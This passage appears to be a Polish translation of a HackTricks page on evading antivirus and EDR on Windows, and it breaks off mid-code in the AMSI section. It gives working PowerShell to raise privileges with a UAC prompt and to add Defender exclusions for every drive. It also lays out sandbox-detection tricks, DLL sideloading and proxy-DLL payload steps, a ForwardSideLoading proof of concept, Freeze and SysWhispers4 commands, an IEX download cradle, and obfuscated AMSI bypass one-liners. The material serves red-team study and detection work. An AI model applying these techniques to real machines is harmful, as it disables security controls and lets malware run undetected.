# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Obejście antywirusa (AV)

{{#include ../banners/hacktricks-training.md}}

**Ta strona została pierwotnie napisana przez** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Zatrzymaj Defendera

- [defendnot](https://github.com/es3n1n/defendnot): narzędzie do zatrzymywania działania Windows Defendera.
- [no-defender](https://github.com/es3n1n/no-defender): narzędzie do zatrzymywania działania Windows Defendera przez podszywanie się pod inny antywirus.
- [Wyłącz Defendera, jeśli masz uprawnienia administratora](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Przynęta UAC w stylu instalatora przed ingerencją w Defendera

Publicznie dostępne loadery podszywające się pod cheaty do gier często są dostarczane jako niepodpisane instalatory Node.js/Nexe, które najpierw **proszą użytkownika o podwyższenie uprawnień** , a dopiero potem unieszkodliwiają Defendera. Przebieg jest prosty:

1. Sprawdź, czy proces działa z uprawnieniami administratora, za pomocą polecenia `net session`. Polecenie to powiedzie się tylko wtedy, gdy wywołujący ma uprawnienia administratora, więc niepowodzenie oznacza, że loader działa jako zwykły użytkownik.
2. Natychmiast uruchom ponownie sam siebie z czasownikiem `RunAs`, aby wywołać oczekiwany monit UAC o zgodę, zachowując oryginalny wiersz poleceń.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Ofiary są już przekonane, że instalują „crackowane” oprogramowanie, więc zwykle akceptują monit, przyznając złośliwemu oprogramowaniu uprawnienia potrzebne do zmiany zasad Defendera.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Wykluczenia `MpPreference` obejmujące wszystkie litery dysków

Po uzyskaniu podwyższonych uprawnień łańcuchy w stylu GachiLoadera maksymalizują martwe pola Defendera, zamiast całkowicie wyłączać usługę. Loader najpierw zabija proces nadzorujący interfejs graficzny (`taskkill /F /IM SecHealthUI.exe`), a następnie dodaje **niezwykle szerokie wykluczenia** , przez co nie można skanować każdego profilu użytkownika, katalogu systemowego i dysku wymiennego:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Najważniejsze obserwacje:

- Pętla przechodzi przez każdy zamontowany system plików (D:\, E:\, pamięci USB itp.), dzięki czemu **każdy przyszły ładunek umieszczony w dowolnym miejscu na dysku zostanie zignorowany**.
- Wykluczenie rozszerzenia `.sys` ma charakter przyszłościowy — napastnicy zachowują możliwość późniejszego ładowania niepodpisanych sterowników bez ponownego ingerowania w Defendera.
- Wszystkie zmiany trafiają do `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, dzięki czemu kolejne etapy mogą potwierdzić, że wykluczenia nadal obowiązują, lub rozszerzyć je bez ponownego wywoływania UAC.

Ponieważ żadna usługa Defendera nie zostaje zatrzymana, naiwne kontrole stanu nadal informują, że „antywirus jest aktywny”, mimo że inspekcja w czasie rzeczywistym nie obejmuje tych ścieżek.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Metodyka unikania wykrycia przez AV**

Obecnie programy antywirusowe stosują różne metody sprawdzania, czy plik jest złośliwy: wykrywanie statyczne, analizę dynamiczną, a w przypadku bardziej zaawansowanych systemów EDR — analizę behawioralną.

### <span class="translation-source-anchor" id="static-detection"></span>**Wykrywanie statyczne**

Wykrywanie statyczne polega na oznaczaniu znanych złośliwych ciągów znaków lub sekwencji bajtów w pliku binarnym albo skrypcie, a także na wyodrębnianiu informacji z samego pliku (np. opisu pliku, nazwy firmy, podpisów cyfrowych, ikony, sumy kontrolnej itp.). Oznacza to, że korzystanie ze znanych, publicznie dostępnych narzędzi może łatwiej doprowadzić do wykrycia, ponieważ prawdopodobnie zostały już przeanalizowane i oznaczone jako złośliwe. Istnieje kilka sposobów na ominięcie tego rodzaju wykrywania:

- **Szyfrowanie**

Jeśli zaszyfrujesz plik binarny, program nie będzie wykrywany przez oprogramowanie antywirusowe, ale potrzebny będzie jakiś moduł ładujący, który odszyfruje go i uruchomi w pamięci.

- **Obfuskacja**

Czasami wystarczy zmienić niektóre ciągi znaków w pliku binarnym lub skrypcie, aby ominąć wykrywanie przez oprogramowanie antywirusowe, ale może to być czasochłonne, w zależności od tego, co próbujesz zatuszować.

- **Własne narzędzia**

Jeśli opracujesz własne narzędzia, nie będą one miały znanych złośliwych sygnatur, ale wymaga to dużo czasu i wysiłku.

> [!TIP]
> Dobrym narzędziem do sprawdzania statycznego wykrywania przez Windows Defender jest [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Dzieli ono plik na wiele segmentów, a następnie zleca programowi Defender skanowanie każdego z nich osobno. Dzięki temu można dokładnie ustalić, które ciągi znaków lub bajty w pliku binarnym zostały oznaczone.

Gorąco polecam obejrzenie tej [playlisty na YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) poświęconej praktycznym metodom unikania wykrywania przez oprogramowanie antywirusowe.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Testy cech PE dla klasyfikatorów statycznych w trybie offline

Spakowane lub zaszyfrowane bajty ładunku to tylko jedno z wejść klasyfikatora statycznego. EMBER2024 wyodrębnia cechy PE, w tym importy, eksporty, sekcje, nagłówki i dane Authenticode.<sup>[[48]](#references)</sup> W jednym eksperymencie z modułem ładującym dodanie 141 importów wyglądających na nieszkodliwe obniżyło wynik złośliwości EMBER2024 o 93%, podczas gdy importy powiązane ze złośliwym oprogramowaniem go podwyższyły. Dotyczy to tego modelu i tych próbek; nie jest to niezawodna metoda ominięcia konkretnego produktu AV/EDR.<sup>[[50]](#references)</sup>

W autoryzowanym teście modułu ładującego należy utrzymać ładunek i ścieżkę wykonania bez zmian, modyfikować jedną zamierzoną zmienną kompilacji w każdej wersji i porównywać wyniki offline. Sprawdź uzyskane cechy PE, ponieważ zmiana kompilacji może wpłynąć na więcej niż jedną grupę cech.<sup>[[49]](#references)[[50]](#references)</sup> Aby zachować zamierzone importy w IAT, wywołuj wybrane interfejsy API Win32 z osiągalnego kodu. Zmieniaj wybór i rozkładaj miejsca wywołań między kompilacjami, zamiast tworzyć stałą funkcję kamuflującą, która może stać się sygnaturą. W eksperymencie odnotowano również niższe wyniki przy prawidłowym podpisie kodu, wpisach eksportu i większej liczbie funkcji powiększających `.pdata`; nieprawidłowy podpis miał niewielki wpływ, a wpływ `.pdata` był mały.<sup>[[50]](#references)</sup>

Pakiet `thrember` udostępnia ekstrakcję cech i modele testowe. Po jego zainstalowaniu użyj `thrember.download_models("models")` z istniejącym katalogiem `models`, a następnie uruchom moduł oceniający z katalogu nadrzędnego: funkcja pomocnicza pobierania zmienia bieżący katalog roboczy. Klasyfikator PE może ocenić katalog z kompilacjami bez przesyłania ich do usługi skanującej:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Podczas porównywania używaj tych samych wersji modelu i ekstraktora cech. Niższy wynik offline pokazuje jedynie reakcję tego klasyfikatora na zmieniony plik binarny; nie dowodzi ominięcia analizy behawioralnej, emulacji ani innego modelu dostawcy.<sup>[[49]](#references)[[50]](#references)</sup> Informacje o [polimorfizmie poszczególnych kompilacji i kamuflażu zewnętrznego pliku binarnego w zwirtualizowanych ładunkach](virtualized-payload-execution.md#camouflaging-the-outer-go-executable) można znaleźć w osobnym opisie modelu wykonania.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Analiza dynamiczna**

Analiza dynamiczna polega na uruchomieniu przez antywirusa Twojego pliku binarnego w piaskownicy i obserwowaniu, czy wykazuje on złośliwą aktywność (np. próbuje odszyfrować i odczytać hasła zapisane w przeglądarce, tworzy zrzut pamięci procesu LSASS itp.). Z tym etapem może być nieco trudniej sobie poradzić, ale oto kilka sposobów na uniknięcie piaskownic.

- **Opóźnienie przed wykonaniem** W zależności od implementacji może to być świetny sposób na ominięcie analizy dynamicznej antywirusa. Antywirusy mają bardzo mało czasu na skanowanie plików, aby nie zakłócać pracy użytkownika, dlatego długie opóźnienia mogą utrudnić analizę plików binarnych. Problem w tym, że wiele piaskownic antywirusowych może po prostu pominąć opóźnienie — zależnie od sposobu jego implementacji.
- **Sprawdzanie zasobów komputera** Piaskownice mają zwykle do dyspozycji bardzo niewiele zasobów (np. < 2 GB pamięci RAM), ponieważ w przeciwnym razie mogłyby spowalniać komputer użytkownika. Można też wykazać się kreatywnością, na przykład sprawdzając temperaturę procesora, a nawet prędkość wentylatorów — nie wszystko będzie dostępne w piaskownicy.
- **Kontrole specyficzne dla komputera** Jeśli chcesz zaatakować użytkownika, którego stacja robocza należy do domeny „contoso.local”, możesz sprawdzić domenę komputera i porównać ją z podaną wartością. Jeśli się nie zgadza, program może zakończyć działanie.

Okazuje się, że nazwa komputera w piaskownicy Microsoft Defender to HAL9TH. Możesz więc przed uruchomieniem złośliwego oprogramowania sprawdzić nazwę komputera. Jeśli jest to HAL9TH, oznacza to, że działasz w piaskownicy Defendera, więc możesz zakończyć działanie programu.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>źródło: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Kilka innych naprawdę dobrych wskazówek od [@mgeeky](https://twitter.com/mariuszbit) dotyczących omijania piaskownic

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord Red Team VX</a> kanał #malware-dev</p></figcaption></figure>

Jak już wspomnieliśmy w tym wpisie, **publiczne narzędzia** prędzej czy później **zostaną wykryte**, więc warto zadać sobie pytanie:

Na przykład, jeśli chcesz zrzucić pamięć procesu LSASS, **czy naprawdę musisz używać Mimikatz**? A może możesz skorzystać z innego, mniej znanego projektu, który również zrzuca pamięć LSASS?

Prawdopodobnie lepsza jest ta druga opcja. Mimikatz to prawdopodobnie jeden z najczęściej wykrywanych przez antywirusy i systemy EDR fragmentów złośliwego oprogramowania, a być może nawet ten najczęściej wykrywany. Sam projekt jest świetny, ale praca z nim w celu ominięcia antywirusów to koszmar, więc po prostu poszukaj alternatyw pozwalających osiągnąć zamierzony cel.

> [!TIP]
> Podczas modyfikowania ładunków w celu uniknięcia wykrycia pamiętaj, aby **wyłączyć automatyczne przesyłanie próbek** w Defenderze. I, proszę, naprawdę **NIE PRZESYŁAJ PRÓBEK DO VIRUSTOTAL** , jeśli zależy Ci na długofalowym unikaniu wykrycia. Jeśli chcesz sprawdzić, czy dany ładunek jest wykrywany przez konkretny antywirus, zainstaluj go na maszynie wirtualnej, spróbuj wyłączyć automatyczne przesyłanie próbek i testuj tam plik, aż uzyskasz zadowalający wynik.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>Pliki EXE a DLL

Gdy tylko jest to możliwe, **wybieraj pliki DLL, aby uniknąć wykrycia**. Z mojego doświadczenia wynika, że pliki DLL są zwykle **znacznie rzadziej wykrywane** i analizowane, więc w niektórych przypadkach jest to prosty sposób na uniknięcie wykrycia (oczywiście pod warunkiem, że ładunek może działać jako DLL).

Jak widać na tym obrazie, wykrywalność ładunku DLL z Havoc wynosi 4/26 w serwisie antiscan.me, podczas gdy dla ładunku EXE wynosi 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>Porównanie zwykłego ładunku EXE Havoc ze zwykłym ładunkiem DLL Havoc w serwisie antiscan.me</p></figcaption></figure>

Teraz pokażemy kilka sztuczek, które można zastosować w przypadku plików DLL, aby działać znacznie bardziej skrycie.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL Sideloading i Proxying

**DLL Sideloading** wykorzystuje kolejność wyszukiwania bibliotek DLL stosowaną przez program ładujący: aplikacja ofiary i złośliwy ładunek są umieszczane obok siebie.

Programy podatne na DLL Sideloading można znaleźć za pomocą [Siofra](https://github.com/Cybereason/siofra) i poniższego skryptu PowerShell:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

To polecenie wyświetli listę programów podatnych na hijacking DLL w katalogu „C:\Program Files\\” oraz pliki DLL, które próbują załadować.

Gorąco polecam **samodzielnie poszukać programów podatnych na DLL Hijacking/Sideloading**. Przy prawidłowym wykonaniu ta technika jest dość dyskretna, ale korzystając z publicznie znanych programów podatnych na DLL Sideloading, możesz łatwo wpaść.

Samo umieszczenie złośliwej biblioteki DLL o nazwie, której program oczekuje podczas ładowania, nie spowoduje załadowania twojego payloadu, ponieważ program oczekuje, że biblioteka DLL będzie zawierać określone funkcje. Aby rozwiązać ten problem, użyjemy innej techniki o nazwie **DLL Proxying/Forwarding**.

**DLL Proxying** przekazuje wywołania wykonywane przez program z biblioteki proxy (i złośliwej) DLL do oryginalnej biblioteki DLL, zachowując w ten sposób funkcjonalność programu i umożliwiając obsługę wykonania payloadu.

Użyję projektu [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) autorstwa [@flangvik](https://twitter.com/Flangvik/)

Oto kroki, które wykonałem:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Ostatnie polecenie utworzy 2 pliki: szablon kodu źródłowego DLL oraz oryginalną bibliotekę DLL ze zmienioną nazwą.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Oto wyniki:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Zarówno nasz shellcode (zakodowany za pomocą [SGN](https://github.com/EgeBalci/sgn)), jak i proxy DLL uzyskały wynik wykrywalności 0/26 w serwisie [antiscan.me](https://antiscan.me)! Nazwałbym to sukcesem.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Gorąco **polecam** obejrzenie [nagrania transmisji S3cur3Th1sSh1t na Twitchu](https://www.twitch.tv/videos/1644171543) poświęconego DLL Sideloadingowi, a także [filmu ippseca](https://www.youtube.com/watch?v=3eROsG_WNpE), aby dowiedzieć się więcej o omówionych przez nas zagadnieniach.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Nadużywanie przekazywanych eksportów (ForwardSideLoading)

Moduły PE systemu Windows mogą eksportować funkcje będące w rzeczywistości „forwarderami”: zamiast wskazywać kod, wpis eksportu zawiera ciąg ASCII w postaci `TargetDll.TargetFunc`. Gdy wywołujący rozwiązuje eksport, program ładujący Windows:

- Załaduje `TargetDll`, jeśli nie została jeszcze załadowana
- Rozwiąże z niej `TargetFunc`

Najważniejsze mechanizmy, które warto zrozumieć:
- Jeśli `TargetDll` jest KnownDLL, zostanie udostępniona z chronionej przestrzeni nazw KnownDLLs (np. ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Jeśli `TargetDll` nie jest KnownDLL, stosowana jest standardowa kolejność wyszukiwania bibliotek DLL, która obejmuje katalog modułu wykonującego rozwiązywanie przekazania.

Umożliwia to pośredni mechanizm sideloadingu: znajdź podpisaną bibliotekę DLL, która eksportuje funkcję przekierowaną do nazwy modułu niebędącego KnownDLL, a następnie umieść w tym samym katalogu tę podpisaną bibliotekę DLL oraz kontrolowaną przez atakującego bibliotekę DLL, której nazwa jest identyczna z nazwą przekierowanego modułu docelowego. Gdy wywołany zostanie przekazywany eksport, program ładujący rozwiąże przekierowanie i załaduje twoją bibliotekę DLL z tego samego katalogu, wykonując jej DllMain.<sup>[[13]](#references)</sup>

Przykład zaobserwowany w systemie Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` nie jest KnownDLL, więc jest wyszukiwana zgodnie ze standardową kolejnością.

PoC (kopiuj i wklej):
1) Skopiuj podpisaną systemową bibliotekę DLL do katalogu z prawem zapisu
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Umieść w tym samym katalogu złośliwą bibliotekę `NCRYPTPROV.dll`. Do wykonania kodu wystarczy minimalna funkcja DllMain; nie musisz implementować przekazywanej funkcji, aby uruchomić DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Uruchom forwardowanie za pomocą podpisanego LOLBina:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Zaobserwowane zachowanie:
- rundll32 (podpisany) ładuje sąsiadującą bibliotekę `keyiso.dll` (podpisaną)
- Podczas rozwiązywania `KeyIsoSetAuditingInterface` moduł ładujący podąża za forwardowaniem do `NCRYPTPROV.SetAuditingInterface`
- Następnie moduł ładujący ładuje `NCRYPTPROV.dll` z `C:\test` i wykonuje jej `DllMain`
- Jeśli `SetAuditingInterface` nie jest zaimplementowana, błąd „brakującego API” pojawi się dopiero po uruchomieniu `DllMain`

Wskazówki dotyczące wyszukiwania:
- Skup się na eksportowanych funkcjach forwardowanych do modułów docelowych, które nie są KnownDLL. KnownDLLs są wymienione pod `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Eksportowane funkcje forwardowane można wyliczyć za pomocą narzędzi takich jak:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Wyszukaj potencjalne cele w spisie forwarderów dla systemu Windows 11: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Pomysły na wykrywanie i obronę:
- Monitoruj LOLBiny (np. rundll32.exe) ładujące podpisane biblioteki DLL ze ścieżek niesystemowych, a następnie niebędące KnownDLL bibliotek DLL o tej samej nazwie bazowej z tego samego katalogu
- Generuj alerty dotyczące łańcuchów procesów/modułów, takich jak: `rundll32.exe` → `keyiso.dll` spoza katalogów systemowych → `NCRYPTPROV.dll` w ścieżkach zapisywalnych przez użytkownika
- Wymuszaj stosowanie zasad integralności kodu (WDAC/AppLocker) i zabraniaj zapisu oraz wykonywania w katalogach aplikacji

## <span class="translation-source-anchor" id="freeze"></span>[**Zamrożenie**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Możesz użyć Freeze, aby potajemnie załadować i wykonać swój shellcode.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Omijanie zabezpieczeń to nieustanna gra w kotka i myszkę: to, co działa dziś, jutro może zostać wykryte, więc nigdy nie polegaj na jednym narzędziu; jeśli to możliwe, spróbuj łączyć kilka technik omijania zabezpieczeń.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Bezpośrednie/pośrednie wywołania systemowe i rozpoznawanie SSN (SysWhispers4)

EDR-y często umieszczają **hooki inline w trybie użytkownika** w procedurach wywołań systemowych w `ntdll.dll`. Aby ominąć te hooki, można wygenerować procedury wywołań systemowych **bezpośrednie** lub **pośrednie** , które ładują prawidłowy **SSN** (numer usługi systemowej) i przechodzą do trybu jądra bez wykonywania przechwyconego punktu wejścia eksportowanej funkcji.<sup>[[32]](#references)</sup>

**Opcje wywołania:**
- **Bezpośrednie (osadzone)**: umieść instrukcję `syscall`/`sysenter`/`SVC #0` w wygenerowanej procedurze (bez odwołania do eksportowanej funkcji `ntdll`).
- **Pośrednie**: przeskocz do istniejącego gadżetu `syscall` wewnątrz `ntdll`, aby przejście do jądra wyglądało na pochodzące z `ntdll` (przydatne do omijania heurystyk); **losowe wywołanie pośrednie** wybiera gadżet z puli przy każdym wywołaniu.
- **Wyszukiwanie sygnatury**: unikaj osadzania na dysku statycznej sekwencji kodów operacji `0F 05`; rozpoznaj sekwencję wywołania systemowego w czasie wykonywania.

**Strategie rozpoznawania SSN odporne na hooki:**
- **FreshyCalls (sortowanie według VA)**: wnioskuj o SSN, sortując stuby wywołań systemowych według adresu wirtualnego zamiast odczytywać bajty stubów.
- **SyscallsFromDisk**: mapuj czysty plik `\KnownDlls\ntdll.dll`, odczytuj SSN z jego sekcji `.text`, a następnie go odmapuj (omija wszystkie hooki w pamięci).
- **RecycledGate**: łącz wnioskowanie o SSN na podstawie sortowania według VA z walidacją kodu operacji, gdy stub jest czysty; w przypadku hooka przechodź na wnioskowanie na podstawie VA.
- **Sprzętowy punkt przerwania**: ustaw DR0 na instrukcji `syscall` i użyj VEH, aby przechwycić SSN z `EAX` w czasie wykonywania, bez analizowania bajtów objętych hookiem.

Przykład użycia SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Podczas analizowania czystych eksportów wywołań systemowych x64 z `ntdll` w celu ustalenia SSN uwzględniaj zarówno `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`), jak i tę samą sekwencję poprzedzoną przez `F3 0F 1E FA` (`endbr64`). Drugi wariant to stub z prefiksem CET: parser zakładający, że SSN zawsze znajduje się pod stałym przesunięciem, go nie wykryje. Jeśli inicjalizacja pośrednich wywołań systemowych się nie powiedzie i program ładujący użyje awaryjnie `GetProcAddress`, wywołania tych eksportów mogą ponownie natrafić na hooki w trybie użytkownika.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Alternatywne eksporty wywołań systemowych w `tprtdll.dll`

Projekt wskazuje, że `tprtdll.dll` to biblioteka DLL podpisana przez Microsoft, obecna w lokalizacji `C:\Windows\System32\` w systemie Windows 11 w kompilacji 26100 i nowszych. Ma ona odrębne adresy kodu niż `ntdll.dll`, dlatego hook modyfikujący wyłącznie punkt wejścia wywołania systemowego w `ntdll` nie modyfikuje odpowiadającego mu stubu w `tprtdll`. W przeciwieństwie do opisanych wyżej metod ustalania SSN, to podejście ładuje `tprtdll.dll` i wywołuje bezpośrednio dostępny eksport `Nt*` lub `Zw*` za pośrednictwem `GetProcAddress`. Sprawdź, czy biblioteka DLL i wymagane eksporty są dostępne, oraz użyj odpowiednich prototypów funkcji NT.<sup>[[55]](#references)</sup>

PoC samowstrzyknięcia używa `tprtdll!NtAllocateVirtualMemoryEx` do alokowania pamięci RW, kopiuje bajty za pomocą `memcpy` i zmienia ochronę regionu na RX za pomocą `tprtdll!ZwProtectVirtualMemory`, a następnie uruchamia wątek za pomocą `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> Wariant międzyprocesowy wymaga dostępnego uchwytu do procesu docelowego i używa `WriteProcessMemory` do kopiowania.<sup>[[57]](#references)</sup> W wykazie eksportów projektu brakuje `NtOpenProcess`, `NtWriteVirtualMemory` i `NtCreateThreadEx`, dlatego nie każdą operację wstrzyknięcia można wykonać za pomocą alternatywnego eksportu.<sup>[[55]](#references)</sup>

PoC nie dowodzi, że `RtlCreateUserThread` jest bezpośrednim stubem wywołania systemowego ani że jego wywołania wewnętrzne omijają hooki `ntdll` tylko dlatego, że eksport został wyszukany w `tprtdll`.<sup>[[56]](#references)</sup> W przykładzie międzyprocesowym osadzone są również adresy `WinExec` i `ExitThread` wyszukane w procesie wstrzykującym; aby ładunek zadziałał, adresy te muszą być prawidłowe w procesie docelowym.<sup>[[57]](#references)</sup>

Omija to wyłącznie hooki ograniczone do odpowiadających im eksportów `ntdll`; nie ukrywa wywołań systemowych przed monitorowaniem na poziomie jądra.<sup>[[55]](#references)</sup> Jeśli chcesz użyć metody wstrzyknięcia, która nie wymaga zdalnego zapisu ani tworzenia nowych wątków, zobacz [Podszywanie się pod nazwę wątku i przejmowanie oczekującego wątku](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (interfejs skanowania w poszukiwaniu złośliwego oprogramowania)

AMSI stworzono, aby zapobiegać „[złośliwemu oprogramowaniu bez plików](https://en.wikipedia.org/wiki/Fileless_malware)”. Początkowo programy antywirusowe potrafiły skanować tylko **pliki na dysku**, więc jeśli udało się jakoś uruchomić ładunki **bezpośrednio w pamięci**, program antywirusowy nie mógł temu zapobiec, ponieważ nie miał wystarczającego wglądu.

Funkcja AMSI jest zintegrowana z następującymi składnikami systemu Windows.

- Kontrola konta użytkownika, czyli UAC (podniesienie uprawnień dla plików EXE, COM, MSI lub instalacji ActiveX)
- PowerShell (skrypty, użycie interaktywne i dynamiczna ewaluacja kodu)
- Windows Script Host (wscript.exe i cscript.exe)
- JavaScript i VBScript
- Makra VBA pakietu Office

Umożliwia rozwiązaniom antywirusowym analizowanie zachowania skryptów, udostępniając ich zawartość w postaci niezaszyfrowanej i niezaciemnionej.

Uruchomienie `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` spowoduje wyświetlenie następującego alertu w programie Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Zwróć uwagę, że dodaje prefiks `amsi:`, a następnie ścieżkę do pliku wykonywalnego, z którego uruchomiono skrypt — w tym przypadku powershell.exe

Nie zapisaliśmy żadnego pliku na dysku, ale i tak zostaliśmy wykryci w pamięci dzięki AMSI.

Co więcej, począwszy od **.NET 4.8**, kod C# również jest analizowany przez AMSI. Dotyczy to nawet `Assembly.Load(byte[])` używanego do uruchamiania kodu w pamięci. Dlatego w przypadku uruchamiania kodu w pamięci zaleca się używanie starszych wersji .NET (takich jak 4.7.2 lub niższe), jeśli chcesz uniknąć wykrycia przez AMSI.

Istnieje kilka sposobów na obejście AMSI:

- **Obfuskacja**

Ponieważ AMSI opiera się głównie na wykrywaniu statycznym, modyfikowanie skryptów, które próbujesz załadować, może być dobrym sposobem na uniknięcie wykrycia.

AMSI potrafi jednak usuwać obfuskację ze skryptów, nawet jeśli mają wiele jej warstw, więc obfuskacja może być złym rozwiązaniem — zależnie od sposobu jej zastosowania. To sprawia, że uniknięcie wykrycia nie jest takie proste. Czasami wystarczy jednak zmienić kilka nazw zmiennych, aby uniknąć problemu, więc wszystko zależy od tego, w jakim stopniu coś zostało oznaczone.

- **Obejście AMSI**

AMSI jest implementowane przez załadowanie biblioteki DLL do procesu powershell (a także cscript.exe, wscript.exe itd.), dlatego można łatwo ingerować w jego działanie, nawet będąc zwykłym użytkownikiem. Ze względu na tę wadę implementacji AMSI badacze znaleźli wiele sposobów na uniknięcie skanowania AMSI.

**Wymuszenie błędu**

Wymuszenie niepowodzenia inicjalizacji AMSI (amsiInitFailed) sprawi, że bieżący proces nie zostanie poddany skanowaniu. Metodę tę jako pierwszy ujawnił [Matt Graeber](https://twitter.com/mattifestation), a firma Microsoft opracowała sygnaturę, aby ograniczyć jej powszechne wykorzystanie.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Wystarczył jeden wiersz kodu PowerShell, aby uniemożliwić działanie AMSI w bieżącym procesie PowerShell. Oczywiście ten wiersz został oznaczony przez samo AMSI, więc aby skorzystać z tej techniki, trzeba go zmodyfikować.

Oto zmodyfikowana metoda obejścia AMSI, zaczerpnięta z tego [Gist na GitHubie](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
